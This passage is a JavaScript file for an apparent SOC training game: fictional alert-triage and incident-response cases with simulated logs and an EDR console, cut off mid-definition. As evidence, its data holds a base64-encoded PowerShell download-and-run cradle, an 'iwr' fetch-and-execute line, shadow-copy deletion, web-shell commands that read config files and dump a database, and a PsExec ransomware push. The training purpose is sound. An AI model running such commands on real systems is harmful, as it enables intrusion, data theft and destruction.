'use strict';
/* SOC track (Downtown): five night-shift alert triage contracts at the Beacon SOC, five incident response
   callouts to client towers, and the SOC certification day at the Cyber Range.
   Verdicts follow one rule: true positive = real malicious activity; benign positive = real activity that is
   expected or approved; false positive = the rule fired on something it was not built to catch.
   Domains end in .hb, public IPs come from the documentation ranges, people and companies are fictional. */

/* ---------- helpers ---------- */
const socRng=s=>()=>(s=(s*16807)%2147483647)/2147483647;
const socT=sec=>{sec=Math.floor(sec);return [Math.floor(sec/3600)%24,Math.floor(sec/60)%60,sec%60].map(x=>String(x).padStart(2,'0')).join(':')};
const socHost=a=>String(a).trim().replace(/^https?:\/\//,'').replace(/[\/:?#].*$/,'');
const SOC_LEAD='Rhea Castellanos, SOC lead';

/* Entra-style sign-in logs, with KQL names as aliases */
const SIGNIN_COLS=[{k:'time',l:'Time'},{k:'user',l:'User'},{k:'ip',l:'IP address'},{k:'app',l:'App'},{k:'result',l:'Result'},{k:'code',l:'ResultType'},{k:'mfa',l:'MFA'},{k:'loc',l:'Location'}];
const SIGNIN_ALIAS={timegenerated:['time'],userprincipalname:['user'],ipaddress:['ip'],appdisplayname:['app'],clientappused:['client'],resulttype:['code'],resultdescription:['result'],location:['loc'],mfadetail:['mfa'],authenticationdetails:['mfa'],devicedetail:['dev'],device:['dev']};
const SIGNIN_FIELDS=['TimeGenerated','UserPrincipalName','IPAddress','AppDisplayName','ClientAppUsed','ResultType','ResultDescription','MfaDetail','Location','DeviceDetail','or the short names time, user, ip, app, client, result, code, mfa, loc, dev'];
const signin=(t,user,ip,o)=>Object.assign({t,time:socT(t),user,ip,app:'Office 365',client:'Browser',result:'Success',code:'0',mfa:'Passed (app)',loc:'Halvern Bay',dev:'Managed laptop (compliant)'},o);
const bySecond=a=>a.sort((x,y)=>x.t-y.t);

/* ---------- EDR console shared by the callouts ----------
   host: {id, ten (other client = out of scope), user, ip, risk, alert, procs:[[pid,ppid,name,user,cmd,note,bad]],
          net:[[pid,proc,remote,proto,note]], tl:[[time,event]], files:[[path,note,bad]], noIso, noIsoScope, noCol}
   bad on a process or file: 1 = the malicious one, or a string that explains why this is not the right target. */
const edrTable=(head,rows)=>{const w=head.map((h,i)=>Math.max(h.length,...rows.map(r=>String(r[i]??'').length)));return [head,...rows].map(r=>r.map((c,i)=>i<r.length-1?String(c??'').padEnd(w[i]):String(c??'')).join('  ')).join('\n')};
const edrBasic=u=>[[4,0,'System','SYSTEM',''],[640,4,'wininit.exe','SYSTEM','C:\\Windows\\System32\\wininit.exe'],[880,640,'svchost.exe','SYSTEM','C:\\Windows\\System32\\svchost.exe -k netsvcs'],[1012,640,'explorer.exe',u,'C:\\Windows\\explorer.exe'],[1690,1012,'msedge.exe',u,'"C:\\Program Files\\Edge\\msedge.exe"']];
function edrCmd(E){return a=>{const st=SH.job.st;st.iso=st.iso||{};st.dead=st.dead||{};st.col=st.col||{};
 const sub=String(a[0]||'').toLowerCase(),hid=String(a[1]||'').toLowerCase(),h=E.hosts.find(x=>x.id===hid);
 if(!sub||sub==='help')return{out:'edr hosts                      every host in the console\nedr procs <host>               running processes\nedr net <host>                 network connections\nedr timeline <host>            what happened, in order\nedr files <host>               files the agent flagged\nedr isolate <host>             cut the host off the network (the EDR link stays up)\nedr kill <host> <pid>          stop a process\nedr quarantine <host> <path>   lock a file away\nedr collect <host>             collect a forensic triage package\nedr release <host>             undo isolation'};
 if(sub==='hosts')return{out:edrTable(['HOST','CLIENT','USER','IP','STATUS','RISK','ALERT'],E.hosts.map(x=>[x.id,x.ten||E.ten,x.user||'-',x.ip,st.iso[x.id]?'ISOLATED':'online',x.risk||'low',x.alert||'-']))};
 if(!['procs','net','timeline','files','isolate','kill','quarantine','collect','release'].includes(sub))return{out:`edr: unknown action ${sub}. Try edr help.`,err:true};
 if(!hid)return{out:`usage: edr ${sub} <host>`,err:true};
 if(!h)return{out:`edr: no host ${hid}. Run edr hosts.`,err:true};
 if(h.ten&&h.ten!==E.ten)return{out:strike(`Out of scope: ${h.id} belongs to ${h.ten}, another client in this console. ${SH.job.code} covers ${E.ten} only.`),err:true,scope:true};
 if(sub==='procs'){const ps=(h.procs||edrBasic(h.user||'user')).filter(p=>!st.dead[h.id+':'+p[0]]);return{out:edrTable(['PID','PPID','PROCESS','USER','COMMAND LINE'],ps.map(p=>[p[0],p[1],p[2],p[3],p[4]+(p[5]?'   ['+p[5]+']':'')]))}}
 if(sub==='net')return{out:h.net&&h.net.length?edrTable(['PID','PROCESS','REMOTE','PROTO','NOTE'],h.net.map(n=>[n[0],n[1],n[2],n[3],(st.dead[h.id+':'+n[0]]?'stopped · ':st.iso[h.id]?'blocked by isolation · ':'')+(n[4]||'')])):'No notable connections.'};
 if(sub==='timeline')return{out:(h.tl||[]).map(x=>x[0].padEnd(10)+x[1]).join('\n')||'No notable events.'};
 if(sub==='files')return{out:(h.files||[]).map(f=>f[0]+(f[1]?'\n    '+f[1]:'')).join('\n')||'No flagged files.'};
 if(sub==='isolate'){if(st.iso[h.id])return{out:`${h.id} is already isolated.`};
  if(h.noIsoScope)return{out:strike(h.noIsoScope),err:true,scope:true};
  if(h.noIso){wrongTry();return{out:h.noIso,err:true}}
  st.iso[h.id]=1;flag('isolate:'+h.id);if(E.after)E.after(st);return{out:`${h.id} isolated. It can reach the EDR console and nothing else. Processes and memory stay as they are, for evidence.`,ok:1}}
 if(sub==='release'){if(!st.iso[h.id])return{out:`${h.id} is not isolated.`};wrongTry();return{out:`Keep ${h.id} isolated until it is cleaned or reimaged. Releasing it now lets the attack carry on.`,err:true}}
 if(sub==='kill'){const pid=String(a[2]||'');if(!pid)return{out:'usage: edr kill <host> <pid>',err:true};const p=(h.procs||edrBasic(h.user||'user')).find(x=>String(x[0])===pid);
  if(!p||st.dead[h.id+':'+pid])return{out:`edr: no process ${pid} on ${h.id}. Run edr procs ${h.id}.`,err:true};
  if(p[6]!==1){wrongTry();return{out:typeof p[6]==='string'?p[6]:`${p[2]} (PID ${pid}) is a normal process. Stopping it would not stop the attack.`,err:true}}
  st.dead[h.id+':'+pid]=1;flag('kill:'+h.id);if(E.after)E.after(st);return{out:`Stopped ${p[2]} (PID ${pid}) on ${h.id}.`,ok:1}}
 if(sub==='quarantine'){const path=a.slice(2).join(' ').trim();if(!path)return{out:'usage: edr quarantine <host> <path>',err:true};const lp=path.toLowerCase();
  const f=(h.files||[]).find(x=>{const q=x[0].toLowerCase();return q===lp||q.split(/[\\/]/).pop()===lp});
  if(!f)return{out:`edr: ${path} is not a flagged file on ${h.id}. Run edr files ${h.id}.`,err:true};
  if(f[2]!==1){wrongTry();return{out:typeof f[2]==='string'?f[2]:`${f[0]} is not the malicious file. Leave it in place as evidence.`,err:true}}
  flag('quar:'+h.id);return{out:`Quarantined ${f[0]} on ${h.id}. The file is locked away and a copy is kept for analysis.`,ok:1}}
 if(sub==='collect'){if(h.noCol){wrongTry();return{out:h.noCol,err:true}}st.col[h.id]=1;flag('collect:'+h.id);
  return{out:`Triage package collected from ${h.id}: memory image, event logs, browser history, USB device history, prefetch.\nSHA-256 of the package logged with the time and your name (chain of custody).`,ok:1}}}}

/* ================= Night shift alert triage (Beacon Tower) ================= */

/* --- triage 1: Saltmarsh Architects sign-ins --- */
const SM_USERS=['hcrane','pcole','jnovak','lmendez','tbaker','rsingh','achoi','dpark','eholm','fgrant','gvoss','ilund','kreed','lfox','mwade','nolsen','oquinn','rmoss','sdunn','tkemp','uboyd','vrios','wfinn','yhart','zcole','reception'];
const SM_SIGNINS=(()=>{const r=socRng(601),ev=[],D='@saltmarsh.hb';
 const test=['hcrane','jnovak','lmendez','tbaker','rsingh','achoi','dpark','fgrant','gvoss','ilund','kreed','lfox'];let t=3900;
 for(const u of test)for(let k=0;k<5;k++){t+=8+Math.floor(r()*30);ev.push(signin(t,u+D,'10.20.0.40',{app:'Saltmarsh VPN',client:'RADIUS',result:'Failure',code:'50126',mfa:'n/a',loc:'Internal network',dev:'HRT-AUDIT-01'}))}
 const order=SM_USERS.slice().sort(()=>r()-.5);t=2*3600+11*60+3;
 for(const u of order){t+=4+Math.floor(r()*5);const ok=u==='pcole';ev.push(signin(t,u+D,'203.0.113.50',{result:ok?'Success':'Failure',code:ok?'0':'50126',mfa:ok?'Not registered':'n/a',loc:'Unknown (hosting provider)',dev:'Unknown (Linux)'}))}
 ev.push(signin(6*3600+58*60+12,'eholm'+D,'198.51.100.23',{dev:'SA-LT-07 (compliant)'}));
 const morning=['hcrane','jnovak','lmendez','tbaker','achoi','dpark','fgrant','kreed','mwade','oquinn','sdunn','vrios'];t=6*3600+30*60;
 for(const u of morning){t+=120+Math.floor(r()*300);ev.push(signin(t,u+D,'198.51.100.23',{}))}
 ev.push(signin(6*3600+41*60+5,'rsingh'+D,'192.0.2.61',{dev:'Personal phone (Outlook app)',client:'Mobile app'}));
 ev.push(signin(7*3600+12*60+40,'nolsen'+D,'192.0.2.88',{}));
 return bySecond(ev)})();

/* --- triage 2: Fenwick & Day web proxy --- */
const FD_PROXY=(()=>{const r=socRng(602),ev=[],ip={'owen.d':'10.30.1.21','ines.f':'10.30.1.22','priya.s':'10.30.1.23','mark.t':'10.30.1.24','lena.w':'10.30.1.25','sam.r':'10.30.1.26'};
 const add=(t,u,m,host,path,o)=>ev.push(Object.assign({t,time:socT(t),user:u,src:ip[u],method:m,host,path,status:200,kb:Math.round(4+r()*180),cat:'Business'},o));
 const normal=[['portal.fenwickday.hb','/cases/','Business'],['mail.fenwickday.hb','/owa/','Business'],['courts.hb','/filings/','Government'],['news.hb','/today','News'],['maps.hb','/route','Travel'],['cdn.officeapps.hb','/static/','Business']];
 for(let t=9*3600;t<10*3600+50*60;t+=25+Math.floor(r()*70)){const u=Object.keys(ip)[Math.floor(r()*6)],n=normal[Math.floor(r()*normal.length)];add(t,u,r()<.12?'POST':'GET',n[0],n[1]+Math.floor(r()*900),{cat:n[2]})}
 const P='fenwickday.sharedfile-view.hb',NR='Newly registered domain';
 add(9*3600+14*60+5,'owen.d','GET',P,'/s/8841',{cat:NR});add(9*3600+14*60+7,'owen.d','GET',P,'/login.css',{cat:NR,kb:6});
 add(9*3600+14*60+41,'owen.d','POST',P,'/login',{cat:NR,status:302,kb:1});add(9*3600+14*60+42,'owen.d','GET','portal.fenwickday.hb','/home',{cat:'Business'});
 add(9*3600+31*60+10,'ines.f','GET',P,'/s/8841',{cat:NR});add(9*3600+31*60+12,'ines.f','GET',P,'/login.css',{cat:NR,kb:6});
 add(9*3600+50*60+2,'mark.t','GET','go.fenwickday.hb','/q4',{status:302,kb:1,cat:'URL shortener'});add(9*3600+50*60+3,'mark.t','GET','portal.fenwickday.hb','/docs/q4-review',{cat:'Business'});
 add(10*3600+5*60+30,'priya.s','GET','training.trainwise.hb','/c/77a1',{cat:'Security awareness'});
 return bySecond(ev)})();

/* --- triage 3: Bright Smile Dental sign-ins --- */
const BS_SIGNINS=(()=>{const r=socRng(603),ev=[],D='@brightsmile.hb',OFF='198.51.100.61';
 for(const [u,t] of [['rbell',7*3600+31*60],['achen',7*3600+45*60],['spatel',8*3600+2*60+11],['lortiz',8*3600+30*60+5],['rbell',8*3600+12*60]])ev.push(signin(t,u+D,OFF,{app:'Practice system',dev:'Front desk or surgery PC (compliant)'}));
 for(const [t,k] of [[8*3600+19*60+40,1],[8*3600+20*60+15,2],[8*3600+21*60+2,3]])ev.push(signin(t,'spatel'+D,'203.0.113.200',{app:'Practice system',result:'Failure',code:'500121',mfa:'Push denied by user',loc:'Port Eskel (7,900 km away)',dev:'Unknown (Linux, Firefox)'}));
 ev.push(signin(8*3600+5*60+30,'achen'+D,'192.0.2.10',{app:'Practice system',loc:'Northport (cloud region)',dev:'BS-LT-03 (compliant)'}));
 ev.push(signin(8*3600+34*60+50,'lortiz'+D,'198.51.100.80',{app:'Practice system',loc:'Port Eskel (geo-IP)',dev:'BS-WS-01 front desk PC (compliant)'}));
 for(let t=7*3600+50*60;t<8*3600+50*60;t+=300+Math.floor(r()*500)){const u=['rbell','achen','lortiz'][Math.floor(r()*3)];ev.push(signin(t,u+D,r()<.5?OFF:'198.51.100.80',{app:'Mail',loc:'Halvern Bay'}))}
 return bySecond(ev)})();

/* --- triage 4: Tidewater Print endpoint alert, decoded in the terminal --- */
const TP_B64='SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADkAOQAvAGEALgBwAHMAMQAnACkA';

/* --- triage 5: Old Town Clinic network flows --- */
const OTC_FLOWS=(()=>{const r=socRng(605),ev=[];
 const add=(t,host,proc,dst,dport,dom,mb)=>ev.push({t,time:socT(t),host,process:proc,dst,dport,domain:dom,mb:Math.round(mb*10)/10});
 for(let k=0;k<15;k++)add(22*3600+10*60+k*60+Math.floor(r()*20),'OTC-WS-02','explorer.exe','10.60.0.5',445,'nb-fs01.otclinic.hb',66+r()*15);
 for(let k=0;k<45;k++)add(3600+k*120+Math.floor(r()*30),'OTC-BKP-01','KeepsafeAgent.exe','198.51.100.200',443,'vault.keepsafe-backup.hb',820+r()*52);
 for(let k=0;k<40;k++)add(3*3600+2*60+k*59+Math.floor(r()*10),'OTC-REC-01','rclone.exe','203.0.113.140',443,'sync.files-mirror.hb',98+r()*14);
 for(let h=22;h<31;h++){for(let w=1;w<=6;w++)add((h%24)*3600+w*90+Math.floor(r()*60),'OTC-WS-0'+w,'AVUpdate.exe','192.0.2.33',443,'updates.vendorav.hb',1+r()*4);
  add((h%24)*3600+1800+Math.floor(r()*200),'OTC-REC-01','sqlservr.exe','10.20.0.15',1433,'otc-db01.otclinic.hb',.2+r()*.5);add((h%24)*3600+2400,'OTC-BKP-01','w32time','192.0.2.123',123,'time.hb',.01)}
 return ev.sort((a,b)=>((a.t+7200)%86400)-((b.t+7200)%86400))})();

/* ================= Incident callouts ================= */

/* --- callout 1: Ledgerline Accounting ransomware --- */
const LEDG_EDR={ten:'Ledgerline Accounting',hosts:[
 {id:'ledg-ws-07',user:'kmoss',ip:'10.50.0.27',risk:'HIGH',alert:'Ransomware behavior: 4,812 files renamed to .lkd',
  procs:[...edrBasic('kmoss'),[2204,1012,'OUTLOOK.EXE','kmoss','"C:\\Program Files\\Office\\OUTLOOK.EXE"'],
   [3310,2204,'WINWORD.EXE','kmoss','WINWORD.EXE /n "C:\\Users\\kmoss\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Invoice_Dec.docm"','','Word only launched the attack. The process doing the damage is its grandchild.'],
   [3388,3310,'powershell.exe','kmoss','powershell.exe -nop -w hidden -c "iwr http://cdn.ledger-docs.hb/v.exe -OutFile $env:TEMP\\winhelpsvc.exe; & $env:TEMP\\winhelpsvc.exe"','','Stopping the PowerShell parent does not stop its child, winhelpsvc.exe (PID 4410), which is the one encrypting files.'],
   [4410,3388,'winhelpsvc.exe','kmoss','C:\\Users\\kmoss\\AppData\\Local\\Temp\\winhelpsvc.exe --all --net','renaming files to .lkd',1]],
  net:[[4410,'winhelpsvc.exe','10.50.0.10:445 (ledg-fs-01)','SMB','writing to \\\\ledg-fs-01\\clients'],[4410,'winhelpsvc.exe','203.0.113.66:443','HTTPS','check-in every 60 s'],[3388,'powershell.exe','198.51.100.140:80 (cdn.ledger-docs.hb)','HTTP','GET /v.exe, finished'],[2204,'OUTLOOK.EXE','10.50.0.12:443','HTTPS','mail server']],
  tl:[['09:41:08','Email received: "Invoice for December" from billing@ledger-docs.hb, attachment Invoice_Dec.docm'],['09:44:30','kmoss opened Invoice_Dec.docm and enabled macros'],['09:44:33','WINWORD.EXE started powershell.exe (PID 3388)'],['09:44:36','powershell.exe downloaded v.exe from cdn.ledger-docs.hb (198.51.100.140)'],['09:44:40','winhelpsvc.exe started from %TEMP% (PID 4410)'],['09:45:02','winhelpsvc.exe ran: vssadmin delete shadows /all /quiet'],['09:46:00','winhelpsvc.exe began renaming files to .lkd on C:\\Users and on \\\\ledg-fs-01\\clients'],['09:52:10','README_LOCKED.txt written to the desktop']],
  files:[['C:\\Users\\kmoss\\AppData\\Local\\Temp\\winhelpsvc.exe','unsigned, 312 KB, first seen 09:44:40',1],['C:\\Users\\kmoss\\Desktop\\README_LOCKED.txt','ransom note','Leave the note as evidence. It is not what encrypts files.'],['C:\\Users\\kmoss\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Invoice_Dec.docm','macro document from the email','Keep the document as evidence. The process to stop is winhelpsvc.exe.']]},
 {id:'ledg-ws-03',user:'mlindgren',ip:'10.50.0.23',tl:[['08:58:12','mlindgren signed in']],noIso:'LEDG-WS-03 shows no signs of compromise. Isolating it only stops Marta working.'},
 {id:'ledg-ws-05',user:'tpatel',ip:'10.50.0.25',tl:[['09:03:40','tpatel signed in']],noIso:'LEDG-WS-05 shows no signs of compromise. Isolating it only stops Tara working.'},
 {id:'ledg-fs-01',user:'svc-files',ip:'10.50.0.10',risk:'MEDIUM',alert:'Mass file changes on \\\\clients, all writes from 10.50.0.27',tl:[['09:46:01','Thousands of renames to .lkd on \\\\clients, every one from 10.50.0.27 (ledg-ws-07)']],
  noIso:'LEDG-FS-01 is where the damage lands, not where it starts: every write comes from LEDG-WS-07 (10.50.0.27). Isolating the file server takes the whole office offline and does not stop the attacker.'},
 {id:'ledg-dc-01',user:'-',ip:'10.50.0.5',noIso:'LEDG-DC-01 shows no signs of compromise. Isolating the domain controller would stop everyone from signing in.'},
 {id:'mr-ws-02',ten:'Marlow Realty',user:'gmarlow',ip:'10.40.1.12'},
 {id:'hm-ws-31',ten:'Halvern Mutual',user:'tvarga',ip:'10.80.3.31'}]};

/* --- callout 2: Marlow Realty mailbox audit log --- */
const MR_AUDIT=(()=>{const r=socRng(612),ev=[],A='a.brooks@marlowrealty.hb';
 const add=(d,t,user,ip,op,detail,o)=>ev.push(Object.assign({k:d*86400+t,time:`Dec ${d} ${socT(t)}`,user,ip,op,client:'Browser',detail,loc:'Halvern Bay'},o));
 const staff=['g.marlow@marlowrealty.hb','t.oneill@marlowrealty.hb','r.diaz@marlowrealty.hb'];
 for(const d of[8,9])for(const u of staff){for(let k=0;k<3;k++){const t=(8+k*4)*3600+Math.floor(r()*3000);if(d===9&&t>10*3600)continue;add(d,t,u,'198.51.100.31',k?'Send':'Sign-in',k?'To: a client; Subject: viewing times':'Success · MFA passed (app)')}}
 add(8,8*3600+52*60+10,A,'198.51.100.31','Sign-in','Success · MFA passed (app)');add(8,12*3600+31*60+44,A,'198.51.100.31','Sign-in','Success · MFA passed (remembered device)',{client:'Mobile app'});
 add(8,14*3600+5*60,A,'198.51.100.31','Send','To: escrow@baycoastescrow.hb; Subject: Re: closing schedule');add(8,17*3600+40*60+2,A,'192.0.2.77','Sign-in','Success · MFA passed (app)');
 add(8,23*3600+29*60+50,A,'203.0.113.88','Sign-in','Success · MFA push approved',{loc:'Port Eskel'});
 add(8,23*3600+31*60+2,A,'203.0.113.88','MailItemsAccessed','212 messages read',{loc:'Port Eskel'});
 add(8,23*3600+52*60+5,A,'203.0.113.88','New-InboxRule','Name "."; if subject or body has invoice, payment, bank, deposit: move to RSS Subscriptions, mark as read',{loc:'Port Eskel'});
 add(8,23*3600+55*60+40,A,'203.0.113.88','Set-Mailbox','ForwardingSmtpAddress = brooks.marlow.realty@quickmail.hb',{loc:'Port Eskel'});
 const clients=['jordan.hale@bayfront.hb','mei.tan@tidepost.hb','sol.ruiz@gullmail.hb','ana.kovac@harborline.hb','ben.ito@bayfront.hb','lia.moss@tidepost.hb','raj.patel@gullmail.hb','eve.lund@harborline.hb','tom.okoro@bayfront.hb','zoe.hart@tidepost.hb','kai.berg@gullmail.hb','ida.cole@harborline.hb','max.ferro@bayfront.hb','uma.sen@tidepost.hb'];
 clients.forEach((c,i)=>add(9,10*60+i*62+Math.floor(r()*20),A,'203.0.113.88','Send',`To: ${c}; Subject: Updated deposit instructions; Attachment: Deposit_instructions.pdf`,{loc:'Port Eskel'}));
 return ev.sort((a,b)=>a.k-b.k).map(({k,...x})=>x)})();

/* --- callout 3: Copperline web server access log --- */
const CO_ACCESS=(()=>{const r=socRng(613),ev=[];const ua=['Mozilla/5.0 (Windows NT 10.0) Edge/131','Mozilla/5.0 (iPhone; iOS 18) Safari','Mozilla/5.0 (Macintosh) Firefox/133','Mozilla/5.0 (Android 15) Chrome/131'];
 const add=(t,ip,m,path,st,b,u)=>ev.push({t,time:socT(t),ip,method:m,path,status:st,bytes:b,ua:u});
 const pages=['/','/products/boots-ridge','/products/jacket-tidal','/products/pack-harbor-30','/cart','/search?q=boots','/static/app.js','/static/style.css','/img/ridge-1.jpg'];
 for(let t=2*3600+30*60;t<3*3600+35*60;t+=8+Math.floor(r()*35)){const ip=`198.51.100.${10+Math.floor(r()*80)}`,p=pages[Math.floor(r()*pages.length)];add(t,ip,'GET',p,r()<.15?304:200,Math.floor(600+r()*40000),ua[Math.floor(r()*4)]);
  if(p==='/cart'&&r()<.4)add(t+40,ip,'POST','/checkout',302,420,ua[0])}
 add(2*3600+41*60+10,'198.51.100.45','POST','/admin/upload.php',200,812,'Mozilla/5.0 (Windows NT 10.0) Edge/131 (staff: dario)');
 const scan=['/admin/','/wp-login.php','/.env','/phpmyadmin/','/backup.zip','/config.php.bak','/server-status','/admin/login.php','/.git/config','/admin/upload.php','/api/v1/users','/old/','/test.php','/uploads/'];
 let t=3*3600+10*60+1;for(let k=0;k<40;k++){const p=scan[k%scan.length];t+=1+Math.floor(r()*4);add(t,'192.0.2.140','GET',p,p==='/admin/upload.php'?200:p==='/admin/'||p==='/server-status'||p==='/uploads/'?403:404,p==='/admin/upload.php'?1240:180,'dirscan/2.1')}
 add(3*3600+14*60+22,'192.0.2.140','POST','/admin/upload.php',200,812,'python-requests/2.31');
 for(const [s,c,b] of[[3*3600+14*60+40,'whoami',9],[3*3600+15*60+2,'id',54],[3*3600+15*60+30,'cat+/var/www/shop/config.php',402],[3*3600+16*60+10,'ls+-la+/var/backups',1210],[3*3600+17*60+45,'mysqldump+shop+--user%3Dshopapp',48211330]])add(s,'192.0.2.140','GET','/uploads/img_2291.php?cmd='+c,200,b,'curl/8.4.0');
 return bySecond(ev)})();
const CO_EDR={ten:'Copperline Outfitters',hosts:[
 {id:'shop-web-01',user:'www-data',ip:'10.90.0.11',risk:'HIGH',alert:'Web server process started a shell (sh -c)',noIso:'Copperline asked you to keep the shop online. Quarantine the web shell instead of cutting the server off.',
  procs:[[1,0,'systemd','root','/sbin/init'],[812,1,'nginx','root','nginx: master process /usr/sbin/nginx'],[813,812,'nginx','www-data','nginx: worker process'],[901,1,'php-fpm','root','php-fpm: master process (/etc/php/8.2/fpm/php-fpm.conf)'],[955,901,'php-fpm','www-data','php-fpm: pool www','','php-fpm runs the whole shop. Stopping it takes the site down and the web shell would still be on disk.'],[4471,955,'sh','www-data','sh -c mysqldump shop --user=shopapp','started 03:17:45 by uploads/img_2291.php','That shell ends on its own when the request ends. Remove what starts it: quarantine the web shell file.']],
  net:[[955,'php-fpm','192.0.2.140 (inbound)','HTTPS','requests to /uploads/img_2291.php'],[4471,'sh','10.90.0.12:3306 (shop-db-01)','MySQL','mysqldump of database shop']],
  tl:[['03:10:01','192.0.2.140 scanned the site: 40 requests in 2 minutes, mostly 404'],['03:14:22','POST /admin/upload.php from 192.0.2.140 wrote uploads/img_2291.php'],['03:14:40','php-fpm (pool www) ran: sh -c whoami'],['03:15:02','php-fpm ran: sh -c id'],['03:15:30','php-fpm ran: sh -c cat /var/www/shop/config.php'],['03:16:10','php-fpm ran: sh -c ls -la /var/backups'],['03:17:45','php-fpm ran: sh -c mysqldump shop --user=shopapp (48 MB sent back)']],
  files:[['/var/www/shop/uploads/img_2291.php','PHP file in the image upload folder, 31 bytes, created 03:14:22',1],['/var/www/shop/config.php','database password inside; read through the web shell at 03:15:30','config.php is the victim here, not the malware. Rotate the secrets in it instead.'],['/var/www/shop/admin/upload.php','upload page with no login check','upload.php is the hole they came in through. It needs a code fix, not quarantine.']]},
 {id:'shop-db-01',user:'mysql',ip:'10.90.0.12',risk:'MEDIUM',alert:'Large export of database shop at 03:17',noIso:'The database is where the data was taken from, not where the attacker is. Isolating it takes the shop offline.'},
 {id:'ledg-ws-07',ten:'Ledgerline Accounting',user:'kmoss',ip:'10.50.0.27'}]};

/* --- callout 4: Halvern Mutual file, USB and web audit --- */
const HM_AUDIT=(()=>{const r=socRng(614),ev=[];const staff={'m.lind':'HM-WS-12','j.osei':'HM-WS-18','k.wu':'HM-WS-22','p.dahl':'HM-WS-27','t.varga':'HM-WS-31'};
 const add=(d,t,u,act,target,detail)=>ev.push({k:d*86400+t,time:`${d===8?'Mon':'Tue'} ${socT(t)}`,user:u,host:staff[u],action:act,target,detail:detail||''});
 for(const d of[8,9])for(const u of Object.keys(staff)){add(d,8*3600+40*60+Math.floor(r()*1500),u,'logon',staff[u],'interactive');
  for(let k=0;k<9;k++)add(d,9*3600+Math.floor(r()*8*3600),u,'file_read',`\\\\hm-fs-02\\claims\\2026\\${['Q3','Q4'][k%2]}\\claim-${4000+Math.floor(r()*900)}.pdf`)}
 add(9,13*3600+12*60,'k.wu','web_upload','files.halvernmutual.hb','board_pack.pptx, 14 MB (company cloud)');
 let t=18*3600+40*60;const files=[];for(let k=0;k<214;k++){t+=4+Math.floor(r()*5);const f=`\\\\hm-fs-02\\claims\\2026\\${['Q1','Q2','Q3','Q4'][k%4]}\\claim-${3000+k*7}.pdf`;files.push(f);add(9,t,'t.varga','file_read',f)}
 add(9,19*3600+7*60+2,'t.varga','usb_insert','E:\\','Kestrel 64GB, serial KX-5520, first time seen on this PC');
 t=19*3600+8*60;files.forEach((f,i)=>{t+=2+(i%3);add(9,t,'t.varga','usb_copy','E:\\claims\\'+f.split('\\').pop(),'from '+f)});
 add(9,19*3600+25*60+30,'t.varga','web_upload','boxdrop.hb','claims_export.zip, 180 MB (personal cloud storage)');
 return ev.sort((a,b)=>a.k-b.k).map(({k,...x})=>x)})();
const HM_EDR={ten:'Halvern Mutual',hosts:[
 {id:'hm-ws-31',user:'t.varga',ip:'10.80.3.31',risk:'MEDIUM',alert:'Insider risk: 214 files to USB, large upload to personal cloud',
  noIso:'Isolating Tomas\'s PC now would tip him off before HR and Legal are ready. Preserve the evidence quietly instead.',
  tl:[['Tue 18:40','t.varga opened 214 claim files on \\\\hm-fs-02\\claims (his usual is about 9 a day)'],['Tue 19:07','USB drive Kestrel 64GB (KX-5520) connected for the first time'],['Tue 19:08','214 files copied to E:\\claims'],['Tue 19:25','claims_export.zip (180 MB) uploaded to boxdrop.hb in the browser']]},
 {id:'hm-ws-12',user:'m.lind',ip:'10.80.3.12'},{id:'hm-ws-18',user:'j.osei',ip:'10.80.3.18'},{id:'hm-ws-22',user:'k.wu',ip:'10.80.3.22'},{id:'hm-ws-27',user:'p.dahl',ip:'10.80.3.27'},
 {id:'mr-ws-02',ten:'Marlow Realty',user:'gmarlow',ip:'10.40.1.12'}]};

/* --- callout 5: Tidelock Logistics outbreak --- */
const TL_BAD=['tl-jump-01','tl-ws-03','tl-ws-05','tl-ws-08','tl-fs-01'];
const tlInfected=(id,user)=>({id,user,ip:'10.70.0.'+({'tl-ws-03':33,'tl-ws-05':35,'tl-ws-08':38,'tl-fs-01':10})[id],risk:'HIGH',alert:'Ransomware: files renamed to .tdl',
 procs:[...edrBasic(user),[620,640,'services.exe','SYSTEM','C:\\Windows\\System32\\services.exe'],[5120,620,'PSEXESVC.exe','SYSTEM','C:\\Windows\\PSEXESVC.exe','installed 01:4x by TIDELOCK\\adm.kline from 10.70.0.20','PSEXESVC only delivered the payload. Stop tlx.exe, then isolate.'],[5188,5120,'tlx.exe','SYSTEM','C:\\ProgramData\\tlx.exe -silent','encrypting',1]],
 net:[[5188,'tlx.exe','198.51.100.150:443 (sync-tidelock.hb)','HTTPS','check-in every 30 s'],[5120,'PSEXESVC.exe','10.70.0.20 (tl-jump-01)','SMB','remote service started from the jump server']],
 tl:[['01:4x','PSEXESVC service installed remotely from tl-jump-01 by TIDELOCK\\adm.kline'],['01:4x','tlx.exe copied to C:\\ProgramData and started'],['01:47','files renamed to .tdl']],
 files:[['C:\\ProgramData\\tlx.exe','ransomware payload, unsigned',1]]});
const TL_EDR={ten:'Tidelock Logistics',after:st=>{if(TL_BAD.every(h=>st.iso[h]))flag('contained')},hosts:[
 {id:'tl-jump-01',user:'adm.kline',ip:'10.70.0.20',risk:'HIGH',alert:'Remote execution: PsExec to 4 hosts',
  procs:[...edrBasic('adm.kline'),[2710,1012,'mstsc-session','adm.kline','RDP session from 10.70.200.15 (VPN pool)'],[3002,2710,'PsExec64.exe','adm.kline','PsExec64.exe \\\\tl-ws-03,tl-ws-05,tl-ws-08,tl-fs-01 -u TIDELOCK\\adm.kline -c -d C:\\ProgramData\\tlx.exe','pushing tlx.exe to 4 hosts','Stopping PsExec now changes little: the payload already runs on the targets. Isolate every infected host.']],
  net:[[2710,'mstsc-session','10.70.200.15 (VPN pool, user adm.kline)','RDP','inbound since 01:15'],[3002,'PsExec64.exe','10.70.0.33, .35, .38, .10','SMB','admin shares on 4 hosts']],
  tl:[['01:12:40','VPN sign-in: adm.kline from 203.0.113.77, password only (no MFA on the VPN), given address 10.70.200.15'],['01:15:05','RDP sign-in to tl-jump-01 as adm.kline from 10.70.200.15'],['01:31:18','adm.kline downloaded tlx.exe from sync-tidelock.hb (198.51.100.150)'],['01:40:02','PsExec64.exe started: targets tl-ws-03, tl-ws-05, tl-ws-08, tl-fs-01'],['01:47:00','first .tdl files appear on the targets']],
